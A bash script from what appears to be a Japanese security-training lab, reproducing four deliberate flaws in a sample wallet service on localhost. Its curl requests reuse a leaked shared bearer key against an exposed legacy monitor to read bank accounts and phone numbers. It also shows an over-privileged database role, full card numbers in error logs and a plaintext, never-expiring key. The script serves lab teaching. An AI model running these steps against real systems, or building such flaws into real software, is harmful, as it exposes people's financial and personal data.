#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の穴を順に確かめる。
# 前提（教材の設定）：運用システムの設定表に置いた監視の共有鍵が、攻撃者に知られている。
# 運用システムへの侵入の手段は公表されていないため、再現しない。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23900}"
BASE_URL="http://127.0.0.1:${PORT}"
LEAKED_KEY="demo-monitor-shared-2021"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d163-wallet" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d163-wallet did not become ready on ${BASE_URL}" >&2
  exit 1
fi

echo "=== [1] Entry path + leaked key: the legacy monitor is reachable from outside and accepts the leaked shared key ==="
code="$(curl -s -o "$TMP_DIR/mon_ready.json" -w '%{http_code}' -m 5 "${BASE_URL}/legacy-monitor/ready")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected legacy monitor via gateway to return 200, got ${code}" >&2
  exit 1
fi
code_m="$(curl -s -o "$TMP_DIR/merchants.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${LEAKED_KEY}" "${BASE_URL}/legacy-monitor/api/merchants")"
code_u="$(curl -s -o "$TMP_DIR/users.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${LEAKED_KEY}" "${BASE_URL}/legacy-monitor/api/recent-users")"
if [[ "$code_m" != "200" || "$code_u" != "200" ]]; then
  echo "FAIL: expected leaked key to be accepted via gateway (merchants=${code_m}, users=${code_u})" >&2
  exit 1
fi
python3 - "$TMP_DIR/mon_ready.json" "$TMP_DIR/merchants.json" "$TMP_DIR/users.json" <<'PY'
import json, pathlib, sys
rd, mer, usr = (json.loads(pathlib.Path(p).read_text(encoding="utf-8")) for p in sys.argv[1:4])
if rd.get("service") != "jusnity-lab-d163-legacy-monitor":
    sys.exit(f"FAIL: unexpected monitor identity {rd}")
banks = [m.get("bank_account", "") for m in mer.get("items", [])]
phones = [u.get("phone", "") for u in usr.get("items", [])]
if len(banks) != 3 or not all(b.startswith("サンプル銀行") for b in banks):
    sys.exit(f"FAIL: expected 3 merchant bank accounts, got {banks}")
if len(phones) < 6 or "090-0000-0011" not in phones:
    sys.exit(f"FAIL: expected user phone numbers, got {phones}")
print(f"REPRODUCED [1]: via the public gateway the leaked shared key read {len(banks)} merchant bank accounts and {len(phones)} user phone numbers.")
PY

echo "=== [2] Monitor data scope: the monitor's DB role can read personal-data columns ==="
docker compose exec -T monitor python3 - <<'PY'
import os, sys, psycopg
with psycopg.connect(os.environ["DATABASE_URL"], autocommit=True) as conn:
    who = conn.execute("SELECT current_user").fetchone()[0]
    phone = conn.execute("SELECT phone FROM lab_users WHERE user_code = 'U-0001'").fetchone()[0]
    bank = conn.execute("SELECT bank_account FROM lab_merchants ORDER BY merchant_id LIMIT 1").fetchone()[0]
    setting = conn.execute("SELECT count(*) FROM lab_ops_settings").fetchone()[0]
if phone != "090-0000-0011" or not bank.startswith("サンプル銀行") or setting < 1:
    sys.exit("FAIL: expected monitor role to read phone, bank_account and ops settings")
print(f"REPRODUCED [2]: monitor role '{who}' reads lab_users.phone, lab_merchants.bank_account and lab_ops_settings.")
PY

echo "=== [3] Error log: a failed charge writes the full card number and holder name ==="
PAN="$(python3 -c '
import secrets
d = [4] + [secrets.randbelow(10) for _ in range(14)]
s = 0
for i, x in enumerate(reversed(d)):
    y = x * 2 if i % 2 == 0 else x
    s += y - 9 if y > 9 else y
print("".join(map(str, d)) + str((10 - s % 10) % 10))')"
HOLDER="LAB HOLDER $(python3 -c 'import secrets; print(secrets.token_hex(4).upper())')"
payload="$(python3 -c 'import json,sys; print(json.dumps({"user_code":"U-0001","card_number":sys.argv[1],"holder_name":sys.argv[2],"amount":99999}))' "$PAN" "$HOLDER")"
code="$(curl -s -o "$TMP_DIR/charge_err.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' -d "$payload" "${BASE_URL}/api/charge")"
if [[ "$code" != "402" ]]; then
  echo "FAIL: expected over-limit charge to return 402, got ${code}" >&2
  exit 1
fi
in_db="$(docker compose exec -T db psql -U postgres -d lab_wallet -t -A -c "SELECT count(*) FROM lab_error_logs WHERE detail LIKE '%${PAN}%' AND detail LIKE '%${HOLDER}%';")"
if [[ "$in_db" != "1" ]]; then
  echo "FAIL: expected the full card number and holder name in lab_error_logs (count=${in_db})" >&2
  exit 1
fi
curl -fsS -m 5 -H "Authorization: Bearer ${LEAKED_KEY}" "${BASE_URL}/legacy-monitor/api/error-logs" > "$TMP_DIR/errlogs.json"
python3 - "$TMP_DIR/errlogs.json" "$PAN" <<'PY'
import json, pathlib, sys
rows = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")).get("items", [])
details = " ".join(str(r.get("detail", "")) for r in rows)
for pan in (sys.argv[2], "4000000000000002", "5500000000000004"):
    if pan not in details:
        sys.exit(f"FAIL: expected card number ending {pan[-4:]} in monitor error logs")
print("REPRODUCED [3a]: the monitor's error-log view shows full card numbers (this run's error and 2 old rows of the terminated system).")
PY
app_log="$(docker compose logs --no-color app 2>/dev/null)"
if [[ "$app_log" != *"$PAN"* ]]; then
  echo "FAIL: expected the full card number in the app's standard output log" >&2
  exit 1
fi
echo "REPRODUCED [3b]: the full card number (ending ${PAN: -4}) is also in the app's standard output log."

echo "=== [4] Leaked credential: the shared key is stored in plain text and still valid inside the network ==="
stored="$(docker compose exec -T db psql -U postgres -d lab_wallet -t -A -c "SELECT count(*) FROM lab_ops_settings WHERE setting_value = '${LEAKED_KEY}';")"
if [[ "$stored" != "1" ]]; then
  echo "FAIL: expected the shared key in lab_ops_settings (count=${stored})" >&2
  exit 1
fi
docker compose exec -T monitor python3 - "$LEAKED_KEY" <<'PY'
import sys, urllib.request
req = urllib.request.Request("http://127.0.0.1:8100/api/metrics", headers={"Authorization": f"Bearer {sys.argv[1]}"})
with urllib.request.urlopen(req, timeout=5) as r:
    if r.status != 200:
        sys.exit(f"FAIL: expected 200, got {r.status}")
print("REPRODUCED [4]: the shared key from the ops settings table works directly on the monitor (no expiry, no revocation).")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
